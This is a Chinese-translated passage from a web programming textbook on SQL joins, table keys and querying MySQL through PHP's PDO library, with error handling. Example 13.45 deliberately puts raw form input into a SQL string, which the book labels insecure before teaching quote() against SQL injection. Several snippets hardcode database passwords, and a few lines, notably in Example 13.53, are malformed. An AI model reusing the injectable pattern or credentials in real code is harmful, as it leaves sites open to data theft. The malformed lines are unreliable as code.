| 933 | Lewis | Abernathy | M | 46169 | Braveheart | 1995 | 8.3 |
| 933 | Lewis | Abernathy | M | 109093 | Fargo | 1996 | 8.2 |
| ... | ... | ... | ... | ... | ... | ... | ... |

68652 行在集中 (0.45 秒)

示例 13.34 笛卡尔积

在我们的示例中，结果输出被截断了，但完整的输出将列出每个演员与每部电影的配对，无论该演员是否出现在该电影中。在所示输出中，actors 表中的第一个演员 Lewis Abernathy 与数据库中的所有电影配对（尽管他唯一出演的电影是《泰坦尼克号》）。

处理结果集大小的一种方法是在代码（即您的 PHP 脚本）中使用 if 语句进行过滤。但在代码中过滤结果是一种低效的解决方案，会浪费大量时间和内存。RDBMS 软件专门针对处理多表连接过滤进行了优化，我们将在下一节中学习。

### 13.3.2 连接

表之间的连接是表的笛卡尔积的一个子集，其中记录只有在满足由 ON 关键字指定的某些条件时才会相互连接。这些条件捕获关系以及每个表中的值如何与其他表中的值相关联。查询中 JOIN 的正确语法如示例 13.35 所示。

> join
> 一种 SQL 操作，用于关联两个或多个表，通常通过它们之间共有的值来实现。





### 示例 13.35 JOIN 子句的语法模板

例如，假设我们想知道电影 Memento 属于哪些类型。我们可以使用 movies 表的 id，并将其与 movies_genres 表中的 movie_id 关联起来，以找出这个问题的答案，如示例 13.36 所示。

```
mysql> SELECT *
-> FROM movies
-> JOIN movies_genres ON id = movie_id
-> WHERE name = 'Memento';
```

| id | 名称 | 年份 | 评分 | movie_id | 类型 |
|---|---|---|---|---|---|
| 210511 | Memento | 2000 | 8.7 | 210511 | 剧情 |
| 210511 | Memento | 2000 | 8.7 | 210511 | 悬疑 |
| 210511 | Memento | 2000 | 8.7 | 210511 | 惊悚 |

3 行记录 (0.00 秒)

### 示例 13.36 JOIN 子句

我们从巨大的笛卡尔积开始（所有电影与所有类型记录关联，即使是不相关电影的类型），然后使用 ON 过滤掉所有行，只保留电影 id 与类型记录 movie_id 相同的行。剩下的就是所有电影与其自身类型的关联。我们还在 WHERE 子句中进行过滤，只要求电影名称为 'Memento' 的结果。剩下的就是电影 Memento 与其所有关联类型的连接。

### 按名称引用表

有时在执行连接时，您希望通过同名列来关联表。在这些情况下，必须使用表名.列名 语法通过表名来消除列名的歧义。例如，如果我们想知道哪些女演员的名字与数据库中的导演相同，可以按照示例 13.37 演示的方式消除连接的歧义。

```
mysql> SELECT *
-> FROM actors
-> JOIN directors ON actors.first_name = directors.first_name
-> WHERE actors.gender = 'F';
```

| id | 名 | 姓 | 性别 | id | 名 | 姓 |
|---|---|---|---|---|---|---|
| 586971 | Sofia | Coppola | F | 15996 | Sofia | Coppola |
| 602370 | Cameron | Diaz | F | 16816 | Cameron | Crowe |

2 行记录 (0.01 秒)

### 示例 13.37 消除列歧义

这种语法可能变得相当冗长。为了使语法更紧凑，您可以给表命名。给表命名很像在编程语言中给变量命名。要给表命名，只需在 FROM 或 JOIN 子句中列出表后，紧接着列出您想要给表的名称即可。示例 13.38 是查找与导演名字相同的女演员的相同查询，但这次我们给 actors 表命名为 a，给 directors 表命名为 d，使查询语法更紧凑。

```
mysql> SELECT *
    -> FROM actors a
    -> JOIN directors d ON a.first_name = d.first_name
    -> WHERE a.gender = 'F';
```

| id | 名 | 姓 | 性别 | id | 名 | 姓 |
|---|---|---|---|---|---|---|
| 586971 | Sofia | Coppola | F | 15996 | Sofia | Coppola |
| 602370 | Cameron | Diaz | F | 16816 | Cameron | Crowe |

2 行记录 (0.01 秒)

### 示例 13.38 为表命名

## 13.3.3 键

现在我们正在执行复杂查询，让我们来看看 imdb 数据库设计的一个特点。您可能会注意到，每个表都有一个或多个 id 列。id 在数据库之外没有任何含义；没有人会把 Cameron Diaz 称为女演员 #602370。那么这些列存在的原因是什么？有些表几乎完全由 id 组成，例如 movies_directors 或 roles。

答案与重复项有关。两个演员可能有相同的名字；例如，有 20 位名为 "Will Smith" 的演员（但只有一位扮演了 Fresh Prince）。两部电影也可能有相同的标题，例如好莱坞不断翻拍经典电影时。如果这些相似的演员或电影在数据库中拥有相同的记录，那将是不好的，因为我们将无法区分它们。id 列确保每个表的每一行都是唯一的。即使两个演员的名字完全相同，这些演员的记录也有不同的 id 值。对于表中的每一行必须是唯一的列称为键。

> 键
> 数据库表中，其值在表的每一行中都必须唯一的列。

数据库设计者（决定数据库中应包含哪些表和列的人）将指定一个或一组列来唯一标识每一行。一个表可以有多个键列；如果是这种情况，则会选择一个或多个作为主键或主键列。

> 主键
> 表中唯一标识每一行的主列或列组。

键通常是大整数 id。使用整数 id 的一个原因是整数比较在计算上成本低，因此 RDBMS 能够快速执行大型查询，并通过整数 id 值连接表。

如前所述，有些表（例如 roles）几乎完全由 id 组成。roles 表的每一行包含三列：actor_id、movie_id 和 role。role 列将具有特定 actor_id 的演员与该演员出演的电影的 movie_id 连接起来。roles 表中的这些列是另一种称为外键的键的示例。外键是包含来自另一表主键值的列。在此示例中，外键 actor_id 引用 actors 表的主键 id，外键 movie_id 引用电影表的主键 id。外键的值不必是唯一的；例如，同一位演员可能出演许多电影，这会导致 roles 表中有许多具有相同 actor_id 的行。

您可能会好奇，为什么其中一些表甚至存在。为什么要有一个名为 movies_genres 的表来存储每部电影的类型，而不是直接在 movies 表中包含一个 genre 列？为什么不将导演的 id 包含在电影表中，而不是有一个单独的 movies_directors 表？这些决定都是数据库设计过程的一部分。有些决定是为了减少冗余或使数据库占用内存更小。其他决定是为了使数据库更整洁或使其设计在概念上更纯粹。如果您感兴趣，请参阅我们关于数据库定义和设计的附录以获取更多信息。

您可以使用 MySQL 命令行解释器中的 DESCRIBE 命令，查看给定数据库表中哪些列充当键，如示例 13.39 所示。

```
mysql> DESCRIBE movies;
```

| 字段 | 类型 | 允许空 | 键 | 默认值 | 额外 |
|---|---|---|---|---|---|
| id | int(11) | NO | PRI | 0 | |
| name | varchar(100) | YES | | NULL | |
| year | int(11) | YES | | NULL | |
| rank | float | YES | | NULL | |

4 行记录 (0.01 秒)

### 示例 13.39 使用 DESCRIBE 查找键

当我们对 movies 使用 DESCRIBE 时，我们看到第四列告诉我们该列是否是键。单词 PRI 表示 id 是 movies 表的主键。

键在 JOIN 中至关重要，因为键通常在 ON 条件中连接。一种常见的模式是将一个表的主键与引用它的第二个表中的外键进行比较。

数据库通常有两种类型的表：一种是带有对象名称的表（例如 actors、directors 和 movies），另一种是带有关系名称的表（例如 directors_genres、movies_directors、movies_genres 和 roles）。对象表通常包含一个主键列来唯一标识每一行中的对象。关系表通常包含引用关系中涉及对象的外键。图 13.4 显示了 imdb 数据库的表及其相互连接方式。

![](img/b9238616310716971170a44e5b96fc70_529_0.png)

### 图 13.4 imdb 表之间关系图

## 13.3.4 设计查询

使用多表查询时，很难看出应该如何连接表以及如何创建查询来回答您的问题。您可以按照以下步骤，帮助您理解如何思考如何创建多表查询。

- 使用 SHOW TABLES 找出可用的表，并使用 DESCRIBE 查看每个表包含的信息。一旦您找出包含所需数据的表，就知道它们会出现在 FROM 子句中。

- 使用 DESCRIBE 找出连接步骤 1 中找到的表的列。如果合适，请查找主键和外键。有时两个表之间没有直接连接，而是有一个连接两者的第三表。再次使用 SHOW TABLES 和 DESCRIBE 来找到这样的连接表。一旦您弄清楚表是如何连接的，就知道 JOIN 的 ON 条件中应存在哪些条件。

- 考虑查询需要的任何其他与连接表无关的条件，例如名称为 'Memento'。这将放在查询的 WHERE 部分中。

- 最后，考虑您想要显示哪些列。这将放在 SELECT 子句中。

### 示例查询：2002 年以来的女喜剧演员

使用这些指南，让我们尝试找出一个复杂查询的答案：哪些女演员主演了 2002 年之后制作的喜剧？首先，让我们思考哪些表包含我们需要的信息。

- 演员的姓名和性别在 actors 表中。

- 要了解电影是否是喜剧，可以查看 movies_genres 表。

我们如何关联这些信息？我们需要知道哪些演员出演了喜剧电影。actors 和 movies_genres 之间没有直接链接，因此我们必须采取更迂回的路线。如果我们知道每位演员出演过哪些电影，就可以检查这些电影中是否有喜剧。因此，似乎我们需要在查询中加入第三个表：

- 电影信息在 movies 表中。

但同样，actors 到 movies 没有直接链接。如果我们想知道每位演员出演过哪些电影，就必须在查询中使用第四个表。从图 13.4 所示的表之间关系来看，我们可以看到 actors 和 movies 之间的连接：

- 演员通过 roles 表与其出演的电影连接。

roles 表将连接 actors 和 movies。因此，在我们的查询中，我们将连接以下表：

```
FROM actors a
JOIN roles r
JOIN movies m
```

上面的 FROM 子句过于笼统，因为它将每个演员与每个角色关联（即使该演员未扮演的角色），并将其与每部电影关联（即使该演员未出演的电影）。我们必须使用 ON 条件来确保将演员与其角色连接，并且仅将这些角色与角色所属的电影连接：



```sql
FROM actors a
JOIN roles r ON r.actor_id = a.id
JOIN movies m ON m.id = r.movie_id
```

现在我们获取了所有演员及其出演的电影，但我们只想获取出演过喜剧电影的演员。我们可以通过查看电影的类型来判断一部电影是否是喜剧，因此我们仍然需要将 movies_genres 连接到我们的查询中。我们可以通过添加一个额外的 JOIN 子句来实现这一点。同样，我们需要一个合适的 ON 条件。条件是我们想要演员出演的电影的类型，这意味着类型记录的 movie_id 必须与电影记录的 id 匹配：

```sql
FROM actors a
JOIN roles r ON r.actor_id = a.id
JOIN movies m ON m.id = r.movie_id
JOIN movies_genres mg ON mg.movie_id = m.id
```

我们查询中最难的部分现在已经写好了。你可能会说：“其余的条件怎么办，比如确保是女演员？”这些也是重要条件，但它们与表的连接无关，因此不应作为 JOIN 子句的一部分。相反，它们将成为查询 WHERE 子句的一部分。有三个过滤条件与连接表无关：我们只查找女演员、只查找喜剧，并且电影必须是在 2002 年之后制作的。因此，我们的 WHERE 子句应该是：

```sql
WHERE a.gender = 'F'
AND mg.genre = 'Comedy'
AND m.year > 2002
```

我们要构建的查询的最后一部分是 SELECT 子句。我们只想要女演员的姓名，因此我们将从 actors 中选择名和姓。完整的查询如示例 13.40 所示。

```sql
mysql> SELECT a.first_name, a.last_name
-> FROM actors a
-> JOIN roles r ON r.actor_id = a.id
-> JOIN movies m ON m.id = r.movie_id
-> JOIN movies_genres mg ON mg.movie_id = m.id
-> WHERE a.gender = 'F'
-> AND mg.genre = 'Comedy'
-> AND m.year > 2002;
-> 
```

| first_name | last_name |
| :--- | :--- |
| Pamela | Abby |
| Tracey | Antosiewicz |
| Debbon | Ayer |
| ... | ... |
| Akiko | Takeshita |
| Lisle | Wilkerson |

27 行记录 (0.00 秒)

### 示例 13.40 带有 JOIN 的完整查询

本章无法讨论 SQL 的更多内容，例如连接的变体（内连接/外连接、左连接/右连接、自然连接）、索引、Top-N 列表、数据库视图、事务、预处理语句、SQL 数据库中允许的数据类型的详细讨论以及空值。其中一些信息在我们的数据库设计附录中有所介绍。要深入理解 SQL，您需要查阅其他来源，例如本章参考文献部分列出的来源。

## 自我检查

- 16. 什么是笛卡尔积？如果对一个有 M 行的表和另一个有 N 行的表进行笛卡尔积运算，会产生多少结果？
- 17. 下面的查询旨在返回所有电影及其类型。它有问题吗？如果有，你会如何修复？

```
SELECT m.name, mg.genre
FROM movies m
JOIN movies_genres mg
```

- 18. 什么是连接？
- 19. 什么是主键？什么是外键？
- 20. 编写查询，列出所有出演过惊悚片的女演员的名/姓。
- 21. 编写查询，按导演执导喜剧的可能性列出导演的名/姓。
- 22. 写一个简洁的英文句子，描述以下查询返回的内容：

```
SELECT a.first_name, a.last_name
FROM actors a
JOIN roles r ON a.id = r.actor_id
WHERE role IN ('Herself', 'Himself');
```

## 13.4 在 PHP 中查询数据库

既然我们知道如何在终端窗口中访问数据库并执行一些基本的 SQL 查询，现在让我们学习如何使用 PHP 在网页中做同样的事情。PHP 的旧版本包含用于连接特定数据库软件的各种函数，例如用于 MySQL 的 mysql_connect 或用于 PostgreSQL（另一种流行的免费数据库程序）的 pg_query。但现在这些函数被认为是不良风格，因为调用过于特定于某个数据库软件产品。如果项目需要切换到另一个数据库包，所有代码都必须修改。

PHP 现在包含一个名为 PDO（PHP 数据对象）的面向对象数据库库，其中包含可以处理任何类型数据库软件且无需大量代码更改的对象。通过这种方式，PDO 充当数据抽象层。PDO 现在是现代服务器上 PHP 的标准组成部分，因此本章将重点介绍 PDO。

要查询数据库，必须执行以下步骤：

- 1. 使用表示要使用的服务器和数据库的参数构造一个新的 PDO 对象。
- 2. 调用 PDO 对象的 query 方法，该方法接受表示 SQL 查询的字符串。
- 3. 检查查询返回的结果行。query 方法返回一个行数组，其索引名称与数据库表中的列对应。

当在终端窗口的 MySQL 客户端中执行查询时，您会立即以文本输出的形式看到结果。但在 PHP 中执行查询时，您必须逐个循环遍历查询结果，并编写自己的代码来按需显示每个结果。数据库行通常在 HTML 中显示为列表项 (li) 或表格行 (tr)。

示例 13.41 显示了对 imdb_small 数据库中 2000 年发布的所有电影进行查询的示例。在接下来的部分中，我们将逐步介绍每个函数及其用法。

```
<h3>Movies Made in 2000</h3>
<ul>
<?php
$db = new PDO("mysql:dbname=imdb_small;host=localhost",
              "jessica", "guinness");
$rows = $db->query("SELECT * FROM movies WHERE year = 2000");
foreach ($rows as $row) {
  ?>
  <li> <?= $row["name"] ?> got a score of <?= $row["rank"] ?> </li>
  <?php
}
?>
</ul>
```

### 2000 年制作的电影

- * Hollow Man 得分 5.3
- * Memento 得分 8.7
- * O Brother, Where Art Thou? 得分 7.8
- * Snatch 得分 7.9

### 13.4.1 连接到数据库

构造 PDO 对象会打开到数据库服务器的连接。构造函数的语法如示例 13.42 所示。（如果您不熟悉在 PHP 中构造和使用对象的语法，可能需要回顾初始 PHP 章节中的相关部分。）

```
$dbh = new PDO("mysql:dbname=database;host=server", "user_name", "password");
```

### 示例 13.42 PDO 对象构造函数的语法模板

传递给 PDO 构造函数的第一个参数是一种称为数据源名称（DSN）的特殊格式字符串。DSN 的格式化方式包含有关所使用的数据库软件类型（例如 mysql）、服务器名称（例如 www.webstepbook.com）以及要连接的数据库名称（例如 imdb_small）的信息。如果省略 DSN 字符串中的 :host-server 部分，则假设您要连接到 localhost，即托管 PHP 页面的同一台计算机。您还可以在 DSN 字符串末尾指定 :port-port，用于在非标准网络端口号上托管 MySQL 软件的服务器。由于本章重点介绍 MySQL 的使用，我们展示了以 mysql: 开头的模板。如果需要使用不同的数据库软件，则会在 DSN 字符串中编写不同的前缀，例如用于 PostgreSQL 的 pgsql、用于 Microsoft SQL Server 的 mssql 或用于 Oracle 的 oci。但无论使用何种数据库软件，我们将讨论的其余代码都不会有任何变化；这是 PDO 的优点之一。参考文献部分有一个链接，指向一个关于 DSN 字符串及如何为各种不同的数据库软件正确设置它们的网站。

传递给 PDO 构造函数的接下来两个参数是 MySQL 用户名和 MySQL 用户的密码。默认情况下，这些参数可以省略，分别设置为匿名和空字符串 ""。但是，在许多系统上这行不通，因为允许匿名访问 MySQL 服务器是一种安全风险。如果您是在课程中学习数据库，大概您的讲师会为您设置数据库帐户，或者如果您正在设置自己的数据库服务器，可能需要为自己创建一个帐户以在 PHP 程序中使用。

如果指定的服务器或数据库名称不正确，提供了错误的用户名或密码，或者数据库服务器不可用，将会发生错误。目前我们将忽略这种可能性，但在后面的部分中我们将讨论如何处理数据库错误。

### 13.4.2 执行查询

| PDO 方法 | 描述 |
|---|---|
| query(sql) | 查询数据库（SELECT）并返回匹配的行 |
| exec(sql) | 修改数据库（例如 UPDATE）并返回匹配的行数 |
| getAttribute(n), setAttribute(n) | 获取或设置数据库连接的各种选项 |
| quote(str) | 转义字符串中的字符以便在 SQL 查询中使用 |
| errorCode(), errorInfo() | 用于了解最近数据库错误的方法 |
| beginTransaction(), commit(), inTransaction(), rollBack() | 用于数据库事务的方法 |
| prepare(sql) | 生成 SQL 预处理语句 |

### 表 13.5 PDO 对象方法





一旦你连接到服务器并选择了数据库，就可以对其进行查询。如果你正在执行本章所示的标准 SELECT 查询，则通过 PDO 对象的 query 方法来完成。其语法如示例 13.43 所示。

```
$rows = $db->query("SQL query");
```

### 示例 13.43 PDO 对象 query 方法的语法模板

参数是一个包含 SQL 查询的字符串。查询遵循本章中我们一直在学习的 SQL 结构和语法。（与 MySQL 控制台不同，你不需要在查询字符串末尾包含分号。）示例 13.43 演示了其用法。

```
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
$rows = $db->query("SELECT name FROM movies WHERE name LIKE '%o%'");
```

### 示例 13.44 调用 query 方法

## 在查询中包含参数

许多网页根据表单参数执行查询。假设我们有一个网页表单，用户在名为 movietitle 的文本框中输入电影标题，我们希望服务器显示该标题电影的制作年份。当用户提交表单时，我们从 $_GET 或 $_POST 数组中访问电影标题：

```
# get query parameter for name of movie
$title = $_GET["movietitle"];
...
```

要搜索用户电影的制作年份，可以将变量 $title 包含在查询字符串中。由于我们的查询位于双引号中，它是一个解释字符串，这意味着可以直接将变量插入其中。示例 13.45 中的代码创建并发出查询。

```
# execute a SQL query on the database (not secure)
$rows = $db->query("SELECT year FROM movies WHERE name = '$title'");
```

### 示例 13.45 SQL 查询中的表单查询参数

请注意，由于标题是字符串，我们必须在查询字符串中用引号将其括起来，就像直接在命令行中输入时一样。假设用户将 Fight Club 作为电影标题输入。使用示例 13.45 中所示的查询，查询将以如下形式发送到服务器：

```
SELECT year FROM movies WHERE name = 'Fight Club';
```

如果没有引号，查询将以以下无效语法发送：

```
SELECT year FROM movies WHERE name = Fight Club;
```

query 方法返回一个 PDOStatement 类型的对象，表示查询匹配的数据库行。如果查询失败，query 返回 FALSE。如果 SQL 语句是 INSERT、UPDATE 或 DELETE，则成功时结果为 TRUE，失败时为 FALSE。

## 常见错误

### WHERE 子句中字符串周围省略引号

在使用解释字符串中的 PHP 变量来构建 MySQL 查询时，很容易忘记应该围绕字符串类型参数的引号。如果忘记，查询将失败，query 返回的值将为 FALSE，如示例 13.46 所示。如果该代码的作者尝试使用 $rows，他/她将收到意外的错误消息。在后面的章节中，我们将描述如何进行适当的错误检查，以捕获 query 结果为 FALSE 的情况。

```
$title = 'Pi';
$rows = $db->query("SELECT year FROM movies WHERE name = $title");
```

### 示例 13.46 常见错误：省略字符串变量周围的引号

如果你正在对数据库进行修改，例如 INSERT、UPDATE 或 DELETE，则应该调用 PDO 对象的 exec 方法，而不是 query。exec 方法返回命令影响的行数，失败时返回 FALSE。如果你不关心影响了多少行，可以忽略返回值。

```
# execute a SQL delete on the database
$db->exec("DELETE FROM movies WHERE year = 1999");
```

如果你将用户输入的查询参数插入到 SQL 查询中，你应该意识到这里存在安全问题。用户可能会尝试输入恶意参数值（例如以 ' 引号开头后跟一些 SQL 命令的值），这会诱骗你的查询返回其他人的私有数据或从数据库中删除数据。这种安全漏洞称为 SQL 注入。为了防止此类情况发生，我们可以通过调用 PDO 对象的 quote 函数将参数编码为安全形式，该函数接受一个值作为参数并返回可安全用于查询的字符串。如果值是字符串，quote 函数还会在值周围加上 ' 引号。示例 13.47 演示了该函数。即将到来的安全章节将更详细地讨论 SQL 注入和参数引用。

### SQL 注入

这是一种常见的针对使用数据库的网站的安全攻击，攻击者能够执行未经授权的 SQL。通过利用不安全的代码。

```
<?php
# connect to imdb_small database on local computer
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");

# get query parameter for name of movie (and sanitize it for use in queries)
$title = $db->quote($_GET["movietitle"]);

# execute a SQL query on the database (securely!)
$rows = $db->query("SELECT year FROM movies WHERE name = $title");
?>
```

### 示例 13.47 安全地将表单参数包含在 SQL 查询中

## 读取查询结果

人们可能会自然地认为 query 方法会以某种表格或二维数组的形式返回查询结果，就像从命令行执行查询时一样。但 PHP 相反地返回一个名为 PDOStatement 的特殊对象。这个对象允许你依次访问查询的每个结果，一次一个。之所以使用这个对象而不是数组，是因为查询可能返回成千上万甚至数百万行。一次性返回查询的所有结果可能会使服务器内存过载。

PDOStatement 对象具有各种你可以调用的方法和属性，但该对象几乎总是以一种特定方式使用：使用 foreach 循环处理所有行。因此我们不会详细介绍其方法。请参阅参考部分，获取一个包含更完整的 PDOStatement 方法列表的页面链接。

你可以对 PDOStatement 对象进行 foreach 循环，在每次循环中，你的循环变量将存储一个表示查询单个结果行的关联数组。返回的关联数组使用列名作为其索引。例如，假设你执行以下查询来查找所有姓氏以“Del”开头的演员：

```
$rows = $db->query("SELECT * FROM actors WHERE last_name LIKE 'Del%'");
foreach ($rows as $row)
{
    # do something with $row ...
}
```

假设查询将匹配数据库中的以下行。

| ID | 名 | 姓 | 性别 |
|---|---|---|---|
| 116634 | Benicio | Del Toro | M |
| 116901 | Michael | Delano | M |
| 116949 | Brian | Delete | M |
| 117395 | Charlie | Dell | M |
| 117653 | Michael | Delorenzo | M |
| 599020 | Maria | Del Rosario Gutiérrez | F |

这意味着在 PHP 代码中，相应的 foreach 循环将重复 6 次。每次循环时，$row 将是一个表示结果中一行的关联数组。关联数组的索引与查询结果中的列名相同，存储在这些数组索引中的值是列的值。因此，第一次循环时，$row 将是一个数组，使得 $row["id"] 是 "116634"，$row["first_name"] 是 "Benicio"，$row["last_name"] 是 "Del Toro"，$row["gender"] 是 "M"。foreach 循环的第二次迭代，$row 将表示第二行结果，使得 $row["id"] 是 "116901"，$row["first_name"] 是 "Michael"，$row["last_name"] 是 "Delano"，以此类推。示例 13.48 显示了一个完整示例，它循环遍历结果并以列表形式显示它们。

```
<h1>Actors whose names begin with &quot;Del&quot;</h1>
<ul>
<?php
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
$rows = $db->query("SELECT * FROM actors WHERE last_name LIKE 'Del%'");
foreach ($rows as $row) {
?>
<li> First name: <?= $row["first_name"] ?>,
Last name: <?= $row["last_name"] ?> </li>
<?php
}
?>
</ul>
```

### 姓名以 "Del" 开头的演员

- 名: Benicio, 姓: Del Toro
- 名: Michael, 姓: Delano
- 名: Brian, 姓: Delete
- 名: Charlie, 姓: Dell
- 名: Michael, 姓: Delorenzo
- 名: Maria, 姓: Del Rosario Gutiérrez

### 示例 13.48 对查询结果使用 foreach 循环

向 query 方法发送查询时很容易出错。第一种错误是发送 SQL 语法不正确的查询。这可能由多种原因引起，包括拼写错误的关键字、表名或列名、遗漏子句、子句顺序错误（例如，将 WHERE 子句放在 FROM 子句之前），或忘记给字符串参数加引号。请记住，当你向 query 方法发送格式错误的查询时，会返回 FALSE。如果你尝试对 FALSE 值执行 foreach 循环，浏览器中会出现如下错误：

> 常见错误
> 格式错误的查询
>
> Warning: Invalid argument supplied for foreach() 在 myfile.php 的第 27 行

即使查询语法正确，查询在逻辑上也可能不正确。在这种情况下，你将获得一个有效的 MySQL 资源对象，但结果中不会包含你期望的数据。假设我们试图查找 2000 年发布的所有电影。我们可以使用以下查询：

```
$rows = $db->query("SELECT id FROM movies WHERE year = 2000");
```

查询结果是只包含单个索引 $row["id"] 的行，存储每个匹配的 id 号。但是假设我们试图在网页上显示每部电影的名称。当我们尝试访问 $row["name"] 时，将得到如下错误：

> 提示：未定义的索引：name 在 myfile.php 的第 34 行

为避免此类错误，在将 SQL 查询插入 PHP 页面之前，请先在 MySQL 控制台中构建查询并确保其正确。一旦查询在控制台中正常工作，再将其插入页面，并在必要时将参数替换为变量。

当你有一个长查询时，可以先将查询字符串存储在变量中，然后以该字符串作为参数调用 query 方法。拥有可读的查询将帮助你和其他人 who


不得不与你的代码一起工作以了解发生了什么并更快地调试错误。你也可以将查询打印到你的 PHP 页面上以确保其正确，如示例 13.49 所示。

```php
$query = "SELECT * FROM movies WHERE name LIKE Fight Club";
print "<p> DEBUG: My query is: $query </p>";
$rows = $db->query($query);
?>
```

![](img/b9238616310716971170a44e5b96fc70_539_0.png)

### 示例 13.49 打印查询并在 MySQL 控制台中测试

你可以从网页复制查询并将其粘贴到控制台中以进行双重检查。在控制台中，你可以充分利用 MySQL 解释器更详细的错误消息。

### 断开连接

在使用查询方法返回的结果并完成数据库连接后，你可以通过将 PDO 对象（我们示例中的 $db）设置为 NULL 来显式关闭连接。从技术上讲，这不是必需的：如果你不这样做，任何打开的数据库连接都会在变量超出作用域或 PHP 脚本运行完毕时自动关闭。显式将连接设为 NULL 的主要好处是，以防脚本因某种原因长时间挂起。在这种情况下，至少脚本稍后的无限循环不会无限期地占用你的数据库连接。因此，在较大的应用程序中，当你知道不再需要连接时，将其设为 NULL 被视为良好做法。

```
$db = NULL; # close database connection
```

## 13.4.3 错误检查

在连接数据库并查询数据库时，有许多事情可能出错，包括数据库宕机、传递错误的用户名或密码、没有数据库或表的适当权限，以及传递格式错误或不正确的查询（如上所述）。出于这些原因，在代码中执行错误检查很重要。

在浏览完上述每个函数后，你可能已经注意到，一般来说，如果函数失败，它会返回 FALSE。我们可以编写代码来显式查找任何 MySQL 函数的 FALSE 结果，并采取适当措施报告失败。

```
$rows = $db->query("SELECT * FROM movies WHERE year = 2000");
if ($rows === FALSE) {
# a database error occurred
}
```

注意使用 == 运算符将 $rows 与 FALSE 进行比较。你可能会想写更短的测试，即 if (!$rows)。但这将是不正确的，因为成功的查询有时会返回 0 行，因此 $rows 数组将为空，并因此按照 PHP 的规则被视为“假值”。空行集不是数据库错误。需要使用 === 进行严格比较，以确定返回的值确实是 FALSE，表示数据库错误，而不是其他假值。

如果确实发生了错误，你可以通过调用 PDO 对象的 errorInfo() 方法来了解更多有关出了什么问题的信息，该方法返回一个关于出了什么问题的数据数组。该数组包含三个元素：前两个元素是错误代码 ID 号，第三个元素是关于出了什么问题的字符串消息。示例 13.50 演示了其用法。

```
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
$rows = $db->query("SELECT * FROM movies WHERE year = 2000");
if ($rows === FALSE) {
    # a database error occurred
    ?>
    <p> Database error: <?= $db->errorInfo()[2] ?> </p>
    <?php
}
```

### 示例 13.50 检测数据库错误

检查 query 或 exec 的 FALSE 结果效果相当不错，但在较大的程序中，在每个数据库命令或查询后仔细检查 FALSE 可能会很繁琐。检查 FALSE 也不能用于某个特定的重要错误情况，即 PDO 对象本身构造失败的情况。当服务器或数据库不可用，或用户名或密码不正确时，就会发生这种情况，还有其他原因。

处理这些错误更强大、更有效的方法是使用异常。异常是一个表示运行中程序中出错的对象。当发生错误时，我们说代码抛出了一个异常。当发生异常时，它会停止整个程序的执行并显示错误消息，除非你编写显式代码来处理错误。处理异常也称为捕获异常。

默认情况下，PDO 对象中的错误不会打印任何输出；它们仅返回 FALSE。但我们可以通过调用 PDO 对象的 setAttribute 方法并传递两个特定的常量值来更改此设置。此更改会导致任何数据库错误都引发异常，从而停止我们的程序。示例 13.51 演示了这一点。该查询无效，因为它拼写错误了单词 SELECT。这会导致一个 PDO 异常，该异常会在生成的页面上显示。

```
$db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$rows = $db->query("SEELCT * FROM movies WHERE year = 2000");
```

> 致命错误：未捕获异常 'PDOException'，消息为 'SQLSTATE[42000]: 语法错误或访问违规：1064 你的 SQL 语法有误；请检查与你的 MySQL 服务器版本对应的手册，以了解在 'SEELCT * FROM movies WHERE year = 2000' 附近使用的正确语法，第 1 行'，位于 /var/www/html/step/php/webbook2ed/pdo_example.php 第 11 行

### 示例 13.51 设置 PDO 在出错时抛出异常

在页面上查看异常显示对于调试很有用，但如果后来发生的数据库错误不是由于程序员错误造成的，例如数据库宕机，我们确实不想输出这样一条充满有关我们源代码的开发人员信息的冗长错误消息。为了更优雅的控制，我们可以捕获异常并明确说明我们希望如何处理它。

在 PHP 中捕获异常时，将可能抛出异常的代码包含在一个称为 try 块的块中。指定要处理的错误类型和处理它的语句的代码放入 catch 块中。合起来这称为 try/catch 语句。示例 13.52 显示了其语法。try 块中的语句逐个执行；如果任何语句生成异常，代码将停止执行 try 块并跳转到 catch 块。catch 块中的代码执行，然后程序在 try/catch 语句之后的点恢复正常执行。

```
try {
 statements that might throw an exception;
 } catch (ExceptionType $name) {
 statements to handle the error;
 }
```

### 示例 13.52 try/catch 语句的语法模板

在数据库错误的情况下，抛出的错误类型称为 PDOException。所有异常都是对象，所有异常对象都有一个名为 getMessage 的方法，该方法返回一个描述确切出了什么问题的字符串。处理异常时，你通常会想要调用此方法。示例 13.53 演示了捕获 PDO 异常并显示更用户友好的错误消息。

```
try {
 $db = new PDO("mysql:dbname=imdb_small", "jessica", "guinness");
 $db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
 $rows = $db->query("SELECT * FROM movies WHERE year = 2000");
 foreach ($rows as $row) {
 ?>
 <li> <?=$row["name"] ?> got a score of <?=$row["rank"] ?> </li>
 <?php
 }
 } catch (PDOException $ex) {
 ?>
 <p>Sorry, a database error occurred. Please try again later.</p>
 <?=(Error details: <em><?=$ex->getMessage() ?></em></p>
 <?php
 }
```

抱歉；发生数据库错误，请稍后再试。

(错误详情：(SQLSTATE[42000]: 语法错误或访问违规：1064 你的 SQL 语法有误；请检查与你的 MySQL 服务器版本对应的手册，以了解在 'SELECT * FROM movies WHERE year = 2000' 附近使用的正确语法，第 1 行)

### 示例 13.53 捕获 PDO 异常

### 错误消息

不要在错误消息中泄露开发人员特定信息，因为攻击者可能会利用它来获取访问权限。

请注意，getMessage 文本仍然包含有关失败的 SQL 查询的详细信息。在专业网站上，不应向用户显示此信息。错误消息可能包含有关你的数据库登录名或密码的详细信息，或者 SQL 查询文本可能包含有关你的数据库表和列的详细信息，这些信息可能对攻击者有用。例如，如果在构造 PDO 对象时输入错误的密码，我们会看到类似这样的错误消息：

```
SQLSTATE[28000] [1045] Access denied for user 'jessica'@'localhost' (using password: YES)
```




这会告诉潜在的攻击者尝试猜测名为“jessica”的用户的密码。我们不希望他们拥有这些信息。更好的结构是只向用户显示第一段（“抱歉……请稍后再试”），并将错误详细信息保存到服务器上的私有日志文本文件中，以便开发者稍后查看。

